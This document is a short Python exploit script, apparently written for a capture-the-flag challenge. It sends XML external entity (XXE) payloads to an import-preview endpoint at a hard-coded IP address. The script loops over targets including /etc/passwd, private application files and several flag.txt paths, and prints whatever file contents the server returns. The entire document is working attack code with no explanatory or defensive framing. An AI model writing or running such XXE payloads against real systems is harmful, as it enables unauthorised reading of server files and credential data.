import urllib.request, urllib.error, time, sys

B = 'http://89.108.127.99:8097'
targets = [
    ('control-dtd', 'file:///app/private/clearing.dtd'),
    ('ledger', 'file:///app/private/ledger-mapping.txt'),
    ('catalog', 'file:///app/private/integration-catalog.xml'),
    ('passwd', 'file:///etc/passwd'),
    ('flag1', 'file:///app/private/flag.txt'),
    ('flag2', 'file:///flag.txt'),
    ('flag3', 'file:///app/flag.txt'),
]
for name, uri in targets:
    xml = ('<?xml version="1.0" encoding="UTF-8"?>'
           '<!DOCTYPE r [<!ENTITY x SYSTEM "' + uri + '">]>'
           '<r><n>&x;</n></r>')
    r = urllib.request.Request(B + '/api/imports/preview', data=xml.encode(),
                               headers={'Content-Type': 'application/xml'}, method='POST')
    try:
        with urllib.request.urlopen(r, timeout=20) as resp:
            body = resp.read().decode('utf-8', 'replace')
            print(f'== {name} {resp.status} ==')
            print(body[:1500])
    except urllib.error.HTTPError as e:
        print(f'== {name} {e.code} ==')
        print(e.read().decode('utf-8', 'replace')[:600])
    time.sleep(0.3)
print('DONE')
